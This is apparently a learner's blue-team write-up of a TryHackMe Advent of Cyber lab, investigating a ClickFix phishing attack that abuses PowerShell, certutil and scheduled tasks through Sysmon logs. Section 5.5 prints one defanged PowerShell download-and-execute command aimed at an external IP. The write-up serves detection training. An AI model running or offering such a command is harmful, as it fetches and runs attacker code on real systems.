# Day 18: Living Off the Land (LOTL)
## Investigating the Abuse of Legitimate Windows Utilities

**Platform:** TryHackMe  
**Event:** Advent of Cyber 2026  
**Category:** Blue Team | Security Operations | Threat Detection | Digital Forensics  
**Focus Areas:** Living Off the Land, ClickFix, PowerShell, LOLBins, Sysmon, Command Execution and Persistence.

---

## 1. Introduction

Modern cyberattacks do not always involve unfamiliar malware, suspicious executables or applications downloaded from unknown websites. Sometimes, attackers achieve their objectives by abusing tools that are already installed on a victim's computer.

This technique is known as **Living Off the Land (LOTL)**.

In this investigation, the GET Bandits compromised the Wareville Power Grid by exploiting legitimate Windows utilities to execute commands, retrieve malicious scripts, download additional payloads and maintain persistence.

What made this attack particularly interesting was that the attackers did not initially need to introduce custom malware onto the victim's machine. Instead, they relied on trusted Windows components, making their activities harder to distinguish from legitimate administrative operations.

The investigation demonstrated why traditional antivirus solutions alone are insufficient for identifying sophisticated attacks. Defenders must understand process behaviour, command-line arguments, network connections and file activity to identify suspicious operations.

This report documents the concepts, investigative techniques, tools and defensive lessons explored during Day 18.

---

## 2. Learning Objectives

The main objectives of this investigation were:

- Understand Living Off the Land attack techniques.
- Identify legitimate Windows binaries that can be abused by attackers.
- Understand ClickFix social engineering attacks.
- Investigate suspicious PowerShell execution.
- Understand Base64-encoded PowerShell commands.
- Analyse Windows Sysmon event logs.
- Identify suspicious network connections.
- Investigate malicious file downloads using legitimate Windows utilities.
- Understand persistence through Windows Scheduled Tasks.
- Learn how to detect malicious behaviour using endpoint telemetry.

---

## 3. Understanding Living Off the Land (LOTL)

### 3.1 What is Living Off the Land?

Living Off the Land is a cybersecurity attack technique in which threat actors abuse legitimate tools and utilities available within an operating system to perform malicious activities.

Rather than introducing unfamiliar applications, attackers use existing system binaries, scripts and administrative utilities to execute commands, download files, modify system configurations or maintain access to compromised machines.

These tools are often trusted by security products because they are legitimate components of the operating system.

For example, PowerShell is a legitimate Windows scripting environment used by administrators to automate tasks and manage systems. However, attackers can also abuse it to execute malicious scripts.

The security problem is therefore not necessarily the tool itself, but how the tool is being used.

### 3.2 Understanding LOLBins

LOLBins stands for **Living Off the Land Binaries**.

These are legitimate operating system binaries that can be abused to perform activities useful to an attacker.

Examples include:

| Binary | Legitimate purpose | Potential malicious abuse |
|---|---|---|
| powershell.exe | Windows scripting and automation | Executing malicious scripts and commands |
| certutil.exe | Certificate management | Downloading malicious files |
| bitsadmin.exe | Managing background transfers | Retrieving attacker-controlled files |
| curl.exe | Transferring data | Downloading payloads or transferring data |
| mshta.exe | Running HTML applications | Executing malicious remote content |
| schtasks.exe | Managing scheduled tasks | Establishing persistence |

The presence of these binaries is not automatically suspicious. They are normal parts of many Windows environments.

Investigators must examine the context in which they execute.

### 3.3 Why LOTL is Effective

**1. Abuse of trusted applications**

Legitimate Windows utilities may have valid digital signatures. However, a valid signature only helps establish the software's publisher and integrity; it does not prove that the current execution is safe.

**2. Limitations of signature-based antivirus**

Traditional signature-based antivirus looks for known malicious patterns, files and code signatures.

When attackers use legitimate utilities, the executable itself may not match any known malware signature.

**3. Blending with normal administrative activity**

System administrators regularly use PowerShell, Command Prompt, certutil and Scheduled Tasks.

Malicious execution can therefore blend into normal system activity.

**4. Reduced forensic visibility**

Some LOTL techniques execute scripts directly in memory instead of writing the complete payload to disk.

This can reduce the amount of traditional file-based evidence available to investigators.

However, fileless execution does not mean an attack leaves no evidence. Process creation, script activity, network connections and other endpoint telemetry may still reveal what happened.

### 3.4 LOLBAS and GTFOBins

Two useful reference projects for understanding legitimate system binaries and their potential abuse are:

- LOLBAS: https://lolbas-project.github.io/
- GTFOBins: https://gtfobins.org/

LOLBAS focuses on Windows binaries, while GTFOBins documents Unix and Linux binaries that can be abused in security-relevant ways.

These projects are useful references for both offensive security researchers and defensive analysts.

---

## 4. Initial Access: Understanding the ClickFix Attack

### 4.1 The Phishing Scenario

The investigation began with a phishing email sent to Marge Reeves.

The message advertised a Winter Paid Leave Program and directed her to a supposed Wareville Paid Leave Claim Portal.

The website requested that she verify she was human before accessing her payment confirmation.

At first glance, the website appeared to contain an ordinary CAPTCHA verification mechanism.

However, the verification process was malicious.

### 4.2 What is ClickFix?

ClickFix is a social engineering technique that tricks users into executing malicious commands on their own devices.

Attackers create fake verification pages, error messages or troubleshooting instructions that persuade victims to copy and execute commands.

In this investigation, the fake CAPTCHA copied a PowerShell command to the victim's clipboard.

The website then instructed Marge to:

1. Open the Windows Run dialog using `Win + R`.
2. Paste the copied command.
3. Execute the command.

By following these instructions, the victim unknowingly initiated the attack.

### 4.3 Why ClickFix is Dangerous

ClickFix exploits human trust rather than relying entirely on a technical vulnerability.

The victim becomes an active participant in executing the malicious command.

In this case, Marge was also using an Administrator account for everyday activities.

This increased the potential impact because the command inherited the privileges of the account executing it.

### 4.4 Security Implications

ClickFix highlights several important security weaknesses:

- Users may execute commands without understanding their purpose.
- Fake verification pages can be used to distribute malicious instructions.
- Excessive administrative privileges increase the potential impact of compromise.
- Traditional email security may not detect an attack when the malicious action happens after the user visits a website.

**Defensive recommendations:**

- Educate users never to paste unfamiliar commands into Run, PowerShell or Command Prompt.
- Apply the principle of least privilege.
- Avoid using administrator accounts for routine activities.
- Monitor suspicious process execution initiated by user-facing applications.
- Restrict unnecessary scripting capabilities where appropriate.

---

## 5. Investigating PowerShell Execution with Sysmon

After understanding how Marge was tricked into executing the command, the investigation moved to Windows event logs.

The file examined was:

`task3-logs.evtx`

The investigation focused on Sysmon telemetry.

### 5.1 What is Sysmon?

Sysmon, short for System Monitor, is a Windows system service and device driver from Microsoft Sysinternals.

It monitors system activity and records detailed events in the Windows Event Log.

Sysmon is useful in security investigations because it provides information about processes, network connections, file creation and other system activities.

Unlike basic process monitoring, Sysmon can provide additional contextual information that helps analysts reconstruct an attack.

### 5.2 Important Sysmon Event IDs

Two event IDs were particularly important in this investigation.

| Event ID | Event name | Purpose |
|---|---|---|
| 1 | Process Create | Records newly created processes |
| 3 | Network Connect | Records network connections initiated by processes |
| 11 | File Create | Records file creation activity |

These events can be correlated to understand how a process was executed, what it communicated with and whether it created files.

### 5.3 Event ID 1: Process Creation

The first step was examining Event ID 1.

This event records process creation information, including details such as:

- Image: The executable involved.
- CommandLine: The command and arguments used.
- ParentImage: The parent process.
- ParentCommandLine: The command line of the parent process.
- User: The account associated with execution.
- ProcessGuid: A unique identifier for correlating process activity.

The investigation revealed that PowerShell had been launched with an encoded command.

The command was not immediately readable because it was Base64 encoded.

### 5.4 Understanding Base64 Encoding

Base64 is an encoding scheme that represents binary data using a set of 64 characters.

It is commonly used to represent data in text-based systems.

In cybersecurity investigations, attackers sometimes use Base64 to make commands less immediately readable.

It is important to understand that Base64 is not encryption.

It does not provide confidentiality or meaningful protection against analysis.

Anyone with the appropriate decoding method can recover the original content.

### 5.5 Decoding the PowerShell Command Using CyberChef

The investigation used CyberChef to decode the command.

Tool:

https://gchq.github.io/CyberChef/

The decoding process involved:

1. Opening CyberChef.
2. Selecting the `From Base64` operation.
3. Adding the `Decode Text` operation.
4. Selecting UTF-16LE (1200) as the character encoding.
5. Examining the decoded output.

UTF-16LE is important here because Windows PowerShell commonly represents encoded command strings using this character encoding before Base64 encoding.

The recovered command was:

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

The URL has been defanged to prevent accidental access to the suspicious infrastructure.

### 5.6 Breaking Down the Command

**IEX**

`IEX` is an alias for `Invoke-Expression`.

It evaluates and executes a supplied string as PowerShell code.

**New-Object**

This PowerShell command creates an instance of a .NET object.

**Net.WebClient**

This is a .NET class used for interacting with web resources.

**DownloadString()**

This method retrieves the contents of a resource from a specified URL and returns it as a string.

**Combined behaviour**

The command creates a WebClient object, retrieves a remote PowerShell script and passes its contents to Invoke-Expression for execution.

This is a download-and-execute technique.

The significant detail is that the downloaded script can be executed directly from memory rather than being saved as a conventional script file first.

### 5.7 Recognising Suspicious PowerShell Parameters

Several command-line indicators can help investigators identify suspicious PowerShell execution.

| Parameter | Meaning | Security significance |
|---|---|---|
| `-EncodedCommand` | Executes a Base64-encoded command | Can conceal the actual command from basic inspection |
| `-enc` | Abbreviated form | May be used to shorten command lines |
| `-w hidden` | Starts PowerShell with a hidden window | Can conceal visible execution from the user |
| `-nop` | NoProfile | Prevents loading the PowerShell profile |
| `-ExecutionPolicy` | Specifies execution policy behaviour | May appear in attempts to change script execution conditions |

These parameters are not inherently malicious.

For example, administrators may legitimately use encoded commands for automation.

Their presence should trigger contextual investigation rather than an automatic conclusion that an attack has occurred.

### 5.8 Event ID 3: Network Connection

After analysing the process creation event, the investigation moved to Sysmon Event ID 3.

This event records network connections associated with monitored processes.

Useful fields include:

- Image
- ProcessGuid
- SourceIp
- SourcePort
- DestinationIp
- DestinationPort
- Protocol

The event helped establish that the PowerShell process attempted to communicate with the suspicious external server.

Correlating Event ID 1 and Event ID 3 provides a clearer picture:

1. PowerShell was executed.
2. The command contained instructions to retrieve a remote script.
3. The process initiated network communication.

This relationship is important because a command containing a download instruction does not, by itself, establish that the connection succeeded.

Network telemetry provides additional evidence.

---

## 6. Downloading Malicious Files Through LOLBins

The next stage of the investigation focused on the script downloaded by PowerShell.

The `update.ps1` script was responsible for retrieving the next stage of the attack.

It abused another legitimate Windows utility: `certutil.exe`.

### 6.1 Understanding certutil.exe

Certutil is a legitimate Windows command-line utility associated with certificate services and certificate management.

It can perform several certificate-related operations, including examining certificates and interacting with certificate stores.

However, some of its functionality can also be abused by attackers.

One example is its URL cache functionality, which can be used to retrieve files from remote locations.

This makes certutil useful to defenders as an investigative indicator when it appears in unexpected contexts.

### 6.2 Why Attackers Abuse certutil

The executable is already present on Windows systems.

Consequently, attackers may not need to introduce a separate download utility.

A security analyst who only examines the executable name may overlook its suspicious behaviour.

The investigation must therefore examine:

- Which process launched certutil.
- What command-line arguments were supplied.
- Which remote address it contacted.
- What file was created.
- Where the resulting file was stored.

### 6.3 Other Windows Utilities That Can Be Abused

**BITSAdmin**

BITSAdmin interacts with the Background Intelligent Transfer Service.

This service is normally used for managing background file transfers, including legitimate system operations.

Attackers may abuse it to retrieve files.

**curl.exe**

Curl is a legitimate command-line data transfer utility.

It can communicate with remote servers and retrieve resources.

**mshta.exe**

MSHTA is associated with executing Microsoft HTML Applications.

Its ability to process HTML application content can be abused in malicious execution chains.

The important lesson is that legitimate functionality can become dangerous when controlled by an attacker.

---

## 7. Investigating the Malicious Download

The next Windows event log file was:

`task4-logs.evtx`

The investigation focused on three Sysmon event IDs.

### 7.1 Event ID 1: Process Creation

The process creation event provided information about the execution of certutil.exe.

The command-line arguments were particularly important because they helped reveal how the utility was being used.

An analyst should not simply record that certutil executed.

They should investigate whether its arguments match normal certificate management activities or suspicious file retrieval behaviour.

### 7.2 Event ID 3: Network Connection

The next step involved examining the network connection associated with the process.

This helped establish whether certutil communicated with an external destination.

Important details include:

- The process responsible for the connection.
- The destination IP address.
- The destination port.
- The network protocol.
- The relationship between the process and the remote destination.

Network connections should be investigated in context, especially when a legitimate Windows binary communicates with an unexpected external host.

### 7.3 Event ID 11: File Creation

The final stage involved examining Sysmon Event ID 11.

This event records file creation activity.

It was particularly important because it helped establish that a file had been created on the victim's machine following the download activity.

The investigation identified the second-stage executable:

`stage2.exe`

The executable had been staged in:

`C:\Windows\`

This demonstrated how the attacker used a legitimate utility to retrieve an additional payload and place it on the compromised system.

### 7.4 Correlating the Evidence

The three event IDs provide complementary evidence.

| Event | Evidence | Investigative value |
|---|---|---|
| ID 1 | certutil.exe execution | Shows which command was executed |
| ID 3 | Network connection | Shows communication with a remote destination |
| ID 11 | File creation | Shows that a file was created |

When correlated, these events help reconstruct the download process.

This is an important SOC investigation skill: individual events may appear harmless, but their relationship can reveal malicious activity.

---

## 8. Persistence Through Windows Scheduled Tasks

After successfully downloading the second-stage executable, the attackers needed to maintain access.

This introduced another important attack concept: persistence.

### 8.1 What is Persistence?

Persistence refers to techniques used by attackers to maintain access to a compromised system over time.

Without persistence, an attacker might lose access after a reboot, process termination or other system interruption.

Attackers therefore seek mechanisms that allow malicious processes to execute again automatically.

### 8.2 Understanding Windows Scheduled Tasks

Windows Task Scheduler is a legitimate Windows component that automates tasks based on configured triggers.

Examples of legitimate scheduled activities include:

- Starting applications during user logon.
- Performing scheduled backups.
- Running maintenance scripts.
- Launching system utilities at specified times.

Attackers can abuse this functionality to automatically execute malicious programs.

### 8.3 Investigating the Malicious Scheduled Task

The final log file examined was:

`task5-logs.evtx`

The investigation focused on Sysmon Event ID 1.

The logs revealed that the GET Bandits created a scheduled task using a name resembling a legitimate Windows update process.

The task was configured to run whenever a user logged on.

This allowed the attacker to establish a mechanism for automatically restarting the malicious executable during subsequent logon events.

### 8.4 Why This Technique Works

Scheduled Tasks are common in Windows environments.

Consequently, defenders cannot assume that every scheduled task is malicious.

The following indicators can help identify suspicious task creation:

- Unfamiliar task names resembling legitimate Windows services.
- Unexpected executable paths.
- Tasks launching executables from unusual directories.
- Unusual command-line arguments.
- Tasks created by unexpected users.
- Tasks that execute at every user logon without a legitimate business reason.

### 8.5 Defensive Monitoring

Security teams should regularly review scheduled task creation and modification.

Windows Security Event Logs can provide additional information about scheduled task registration and execution.

Relevant Windows Security event IDs include:

- 4698 – A scheduled task was created.
- 4699 – A scheduled task was deleted.
- 4700 – A scheduled task was enabled.
- 4701 – A scheduled task was disabled.
- 4702 – A scheduled task was updated.

These events can complement Sysmon telemetry during persistence investigations.

---

## 9. Reconstructing the Complete Attack Chain

The investigation demonstrated how the GET Bandits used several legitimate Windows capabilities to compromise the Wareville Power Grid.

The attack can be reconstructed as follows:

### Stage 1: Initial Access

The victim received a phishing email containing a link to a fake payment portal.

### Stage 2: Social Engineering

The fake CAPTCHA used the ClickFix technique to trick the victim into copying and executing a PowerShell command.

### Stage 3: Command Execution

PowerShell executed an encoded command that downloaded and executed a remote script.

### Stage 4: Payload Delivery

The downloaded script abused certutil.exe to retrieve the second-stage executable.

### Stage 5: File Creation

The second-stage executable was placed in the Windows directory.

### Stage 6: Persistence

The attackers registered a scheduled task that launched the executable whenever a user logged on.

### Attack Chain Summary

| Stage | Technique | Evidence / Component |
|---|---|---|
| Initial access | Phishing | Winter Paid Leave email |
| User execution | ClickFix | Fake CAPTCHA |
| Command execution | PowerShell abuse | Sysmon Event ID 1 |
| Remote communication | Script download | Sysmon Event ID 3 |
| Payload delivery | certutil abuse | Event IDs 1 and 3 |
| File creation | Second-stage payload | Sysmon Event ID 11 |
| Persistence | Scheduled Task | Process creation telemetry |

---

## 10. Detection and Mitigation Strategies

The investigation demonstrated that detecting LOTL requires behavioural analysis rather than relying entirely on file signatures.

### 10.1 Monitor PowerShell Activity

Monitor suspicious PowerShell execution, especially encoded commands, hidden windows and unexpected remote script retrieval.

Useful telemetry sources include:

- Sysmon.
- PowerShell Script Block Logging.
- PowerShell Module Logging.
- Windows process creation auditing.

PowerShell Script Block Logging can provide additional visibility into script content when appropriately configured.

### 10.2 Monitor Parent-Child Process Relationships

Process relationships can reveal suspicious execution chains.

For example, an unexpected chain involving explorer.exe, PowerShell and certutil may deserve investigation.

However, parent-child relationships must be interpreted in context.

### 10.3 Monitor Network Connections

Investigate unusual outbound connections initiated by administrative utilities.

Pay particular attention to unexpected destinations, unfamiliar external servers and processes that do not normally require internet access.

### 10.4 Monitor File Creation

Correlate file creation events with the process responsible for creating them.

Unexpected executable creation in sensitive directories should be investigated.

### 10.5 Monitor Persistence Mechanisms

Review scheduled task registration and modification.

Investigate tasks with suspicious names, unexpected execution paths or unusual logon triggers.

### 10.6 Apply Least Privilege

Users should not perform routine activities using administrator accounts.

Reducing unnecessary privileges limits the potential impact of successful social engineering attacks.

### 10.7 Strengthen User Awareness

Employees should understand that legitimate-looking verification pages can be malicious.

Users should never execute unfamiliar commands simply because a website instructs them to do so.

---

## 11. Practical Skills and Tools Explored

| Tool / Technology | Skills developed |
|---|---|
| Windows Event Viewer | Opening and examining EVTX logs |
| Sysmon | Analysing process, network and file activity |
| CyberChef | Decoding Base64-encoded commands |
| PowerShell | Understanding command execution and scripting abuse |
| certutil.exe | Recognising abuse of legitimate Windows utilities |
| Windows Task Scheduler | Understanding persistence mechanisms |
| LOLBAS | Researching potentially abused Windows binaries |
| GTFOBins | Understanding similar Unix/Linux binary abuse techniques |

---

## 12. Important Cybersecurity Concepts

### Fileless Malware

Fileless malware refers to malicious activity that relies heavily on legitimate system components and memory-based execution instead of traditional executable files.

It is important to remember that fileless attacks may still create files at certain stages. The term does not mean that absolutely no files are ever involved.

### Command and Control (C2)

Command and Control refers to communication between compromised systems and attacker-controlled infrastructure.

Attackers may use these communications to retrieve instructions, download additional payloads or transmit information.

### Process Injection and Process Execution

Process execution involves starting a program or process.

Process injection is a separate technique in which malicious code is introduced into another running process.

Although both can appear in LOTL investigations, they should not be treated as the same technique.

### Defence in Depth

Defence in Depth involves implementing multiple layers of security controls.

For example, email filtering, endpoint monitoring, user education, least privilege and network monitoring can work together to reduce the likelihood and impact of compromise.

---

## 13. Key Lessons and Personal Reflection

Day 18 provided a deeper understanding of how attackers can abuse legitimate operating system functionality.

One of the most important lessons was that the presence of a trusted Windows utility does not automatically indicate legitimate activity.

PowerShell, certutil and Scheduled Tasks all have legitimate purposes. However, attackers can manipulate their functionality to perform malicious operations.

I also learned the importance of correlating different sources of endpoint telemetry.

Sysmon Event ID 1 helped reveal process execution, Event ID 3 provided network connection information, and Event ID 11 helped identify file creation.

Examining these events together provided a more complete picture of the attack.

Another important lesson was the role of social engineering. The ClickFix technique demonstrated how an attacker can manipulate a user into executing commands without relying on a traditional malicious attachment.

From a defensive perspective, I learned that effective threat detection requires understanding normal system behaviour and identifying deviations from it.




---

## 14. Conclusion

Day 18 demonstrated how attackers can compromise systems by abusing legitimate Windows utilities instead of relying exclusively on custom malware.

The GET Bandits used phishing and ClickFix to manipulate a user into executing a PowerShell command. They then abused certutil to retrieve an additional executable and used Windows Scheduled Tasks to maintain persistence.

Through Sysmon event analysis, the investigation highlighted how process creation, network connections and file creation can be correlated to reconstruct malicious activity.

The most important lesson from this investigation is:

**A legitimate tool can still be used for malicious purposes. Effective detection requires analysing behaviour, execution context and relationships between system events rather than trusting applications based solely on their names or digital signatures.**

This investigation strengthened my understanding of endpoint monitoring, Windows event analysis, threat detection and the importance of behavioural-based security monitoring.

---

**Learning Progress:** Advent of Cyber 2026 – Day 18 Completed.

**Focus:** Blue Team | SOC Analysis | Threat Detection | Windows Forensics | Living Off the Land

#TryHackMe #AdventOfCyber2026 #Cybersecurity #SOCAnalyst #BlueTeam #DFIR #ThreatDetection
